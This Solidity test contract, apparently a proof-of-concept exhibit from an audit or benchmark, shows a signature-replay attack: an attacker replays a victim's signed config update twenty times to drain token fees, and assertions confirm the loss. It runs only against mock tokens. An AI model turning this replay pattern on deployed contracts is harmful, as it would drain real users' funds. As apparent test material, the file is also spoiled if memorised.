// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_456_L03_r1 is ExhibitHarness {
    address private victim;
    address private attacker;
    uint256 private constant VICTIM_PK = 0xB0B;
    uint256 private constant FEE = 5e18;
    uint256 private constant REPLAYS = 20;
    string private constant NEW_CONFIG = "updatedConfig";
    bytes32 private pid;
    bytes32 private reqID;
    bytes private sig;

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xBAD);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _configure();
        _createAndPickup();
        _sign();
        _legitUpdate();

        uint256 beforeBal = mockToken.balanceOf(victim);
        _replay();
        uint256 afterBal = mockToken.balanceOf(victim);

        assertEq(beforeBal - afterBal, FEE * REPLAYS, "replay did not drain victim");
        assertLt(afterBal, beforeBal, "no victim loss");
    }

    function _configure() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), FEE);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAndPickup() private {
        pid = bytes32(uint256(0x1234));
        vm.prank(victim);
        reqID = blueprint.createAgentWithToken(
            pid, "proposal", address(0), "https://example.com", address(mockToken)
        );
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, reqID);
    }

    function _sign() private {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, NEW_CONFIG, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function _legitUpdate() private {
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, reqID, NEW_CONFIG, sig
        );
    }

    function _replay() private {
        vm.startPrank(attacker);
        for (uint256 i = 0; i < REPLAYS; i++) {
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken), pid, reqID, NEW_CONFIG, sig
            );
        }
        vm.stopPrank();
    }
}
